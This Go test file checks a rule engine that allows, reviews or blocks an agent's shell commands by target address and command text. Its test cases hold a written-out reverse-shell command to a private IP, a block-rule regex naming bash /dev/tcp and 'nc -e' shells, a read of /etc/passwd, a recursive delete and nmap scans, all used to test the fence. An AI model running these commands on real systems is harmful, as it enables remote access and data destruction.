package scoperules

// The project command fence (4zdesign/20): command-like tool calls judge on a
// project rule section that names both the command's TARGETS and its CONTENT.
// One row is an object {id, action, target, content, desc}; target matches
// every address the command touches, content matches the raw command text;
// first hit wins, a miss falls to the section default. The tests pin the
// operator-visible contract: what a command may touch, what a command may do,
// and what the executor reads back when the fence refuses.

import (
	"strings"
	"testing"
)

func commandSet(t *testing.T, raw string) *Set {
	t.Helper()
	set, err := Parse([]byte(raw))
	if err != nil {
		t.Fatalf("parse: %v", err)
	}
	return set
}

// The command section rides the same manifest document as the traffic table;
// a control plane (or node) without it must keep working byte for byte.
func TestParseCommandSection(t *testing.T) {
	if _, err := Parse([]byte(`{"enabled":true,"default_action":"record","rules":[],"command":{"enabled":true,"default_action":"review","rules":[{"id":"cf-1","action":"record","target":"10.0.128.0/18","content":"*"}]}}`)); err != nil {
		t.Fatalf("command section rejected: %v", err)
	}
	// A document without the section is the historical shape.
	if _, err := Parse([]byte(`{"enabled":true,"default_action":"record","rules":[]}`)); err != nil {
		t.Fatalf("plain table rejected: %v", err)
	}
	for name, doc := range map[string]string{
		"bad action":     `{"enabled":true,"default_action":"record","rules":[],"command":{"enabled":true,"default_action":"review","rules":[{"id":"cf-1","action":"deny","target":"*","content":"*"}]}}`,
		"bad regex":      `{"enabled":true,"default_action":"record","rules":[],"command":{"enabled":true,"default_action":"review","rules":[{"id":"cf-1","action":"block","target":"*","content":"(unclosed"}]}}`,
		"bad target":     `{"enabled":true,"default_action":"record","rules":[],"command":{"enabled":true,"default_action":"review","rules":[{"id":"cf-1","action":"record","target":"bad host/path","content":"*"}]}}`,
		"bad default":    `{"enabled":true,"default_action":"record","rules":[],"command":{"enabled":true,"default_action":"allow","rules":[]}}`,
		"no target cell": `{"enabled":true,"default_action":"record","rules":[],"command":{"enabled":true,"default_action":"review","rules":[{"id":"cf-1","action":"record","content":"*"}]}}`,
	} {
		if _, err := Parse([]byte(doc)); err == nil {
			t.Fatalf("%s: accepted an invalid command section", name)
		}
	}
}

func TestCommandTargets(t *testing.T) {
	cases := []struct {
		name string
		cmd  string
		want []string
	}{
		{"plain ip", `nmap -sV 10.0.169.138 -p 80`, []string{"10.0.169.138"}},
		{"url hosts", `curl http://1.2.3.4/x http://a.example.com/y`, []string{"1.2.3.4", "a.example.com"}},
		{"user at host", `ssh admin@10.0.0.5`, []string{"10.0.0.5"}},
		{"dns server and domain", `dig @10.0.100.135 internal.example.com`, []string{"10.0.100.135", "internal.example.com"}},
		{"loopback exempt", `curl http://127.0.0.1:8080/x http://localhost/a`, nil},
		{"version not a target", `pip install opencv-python==4.10.0.84`, nil},
		{"script file not a target", `bash scan.sh && python3 run.py`, nil},
		{"cidr argument", `nmap -p- 10.0.0.0/8`, []string{"10.0.0.0/8"}},
		{"domain with port", `curl example.com:8080/x`, []string{"example.com"}},
		{"dedupe", `ping -c 2 1.2.3.4 1.2.3.4`, []string{"1.2.3.4"}},
		{"ipv6 literal", `curl 'http://[::1]:8080/'`, nil},
		{"quoted url", `curl "https://tsecbench.zc.tencent.com/openapi/v1/challenges"`, []string{"tsecbench.zc.tencent.com"}},
	}
	for _, tc := range cases {
		got := CommandTargets(tc.cmd)
		if len(got) != len(tc.want) {
			t.Fatalf("%s: targets = %v, want %v", tc.name, got, tc.want)
		}
		for i := range got {
			if got[i] != tc.want[i] {
				t.Fatalf("%s: targets = %v, want %v", tc.name, got, tc.want)
			}
		}
	}
}

const cmdSetJSON = `{
	"enabled": true, "default_action": "record", "rules": [],
	"command": {
		"enabled": true, "default_action": "review",
		"rules": [
			{"id": "cf-block", "action": "block", "target": "*", "content": "(?i)(bash\\s+-i\\b[^|]*>&\\s*/dev/(tcp|udp)/|\\bnc\\b[^|]*\\s-e\\s)", "desc": "反弹 shell"},
			{"id": "cf-cross", "action": "review", "target": "10.0.128.0/18", "content": "\\brm\\s+-[a-zA-Z]*r", "desc": "范围内禁递归删除"},
			{"id": "cf-range", "action": "record", "target": "10.0.128.0/18", "content": "*"}
		]
	}
}`

func TestJudgeCommand(t *testing.T) {
	set := commandSet(t, cmdSetJSON)
	cases := []struct {
		name   string
		cmd    string
		action string
		ruleID string
		missed bool
	}{
		{"in-range recon passes", `nmap -sV 10.0.169.138 -p 80`, "record", "cf-range", false},
		{"out-of-range target refuses under default", `nmap -sV 10.0.99.1`, "review", "", true},
		{"reverse shell refuses on content alone", `bash -i >& /dev/tcp/10.0.169.5/4444 0>&1`, "block", "cf-block", false},
		{"recursive delete in range holds", `rm -rf /opt/target/data`, "review", "cf-cross", false},
		{"mixed command refuses whole", `nmap 10.0.169.138 10.0.99.1`, "review", "", true},
		{"local command passes the object whitelist", `cat /etc/passwd | grep -i flag`, "record", "cf-range", false},
	}
	for _, tc := range cases {
		verdict, judged := set.JudgeCommand(tc.cmd)
		if !judged {
			t.Fatalf("%s: not judged", tc.name)
		}
		if verdict.Action != tc.action || verdict.RuleID != tc.ruleID || verdict.DefaultMissed != tc.missed {
			t.Fatalf("%s: verdict = %v (rule=%q missed=%v), want action=%s rule=%q missed=%v",
				tc.name, verdict.Action, verdict.RuleID, verdict.DefaultMissed, tc.action, tc.ruleID, tc.missed)
		}
	}
	// The refusal names the out-of-range targets so the control plane can queue
	// the asset with an address.
	verdict, _ := set.JudgeCommand(`nmap 10.0.169.138 10.0.99.1`)
	if !strings.Contains(verdict.Reason, "target=10.0.99.1") {
		t.Fatalf("refusal reason does not name the refused target: %q", verdict.Reason)
	}
	if !strings.Contains(verdict.Reason, "只覆盖直接写在命令里的地址") {
		t.Fatalf("refusal reason does not state the lexical boundary: %q", verdict.Reason)
	}
}

func TestJudgeCommandDisabled(t *testing.T) {
	set := commandSet(t, `{"enabled":true,"default_action":"record","rules":[],"command":{"enabled":false,"default_action":"review","rules":[]}}`)
	if _, judged := set.JudgeCommand(`nmap 10.0.99.1`); judged {
		t.Fatal("a disabled command section judged a command")
	}
	// The traffic table keeps its own switch: the traffic judge still judges.
	if _, judged := set.Judge("GET", "http://10.0.99.1/x"); !judged {
		t.Fatal("disabling the command section disabled the traffic table")
	}
}
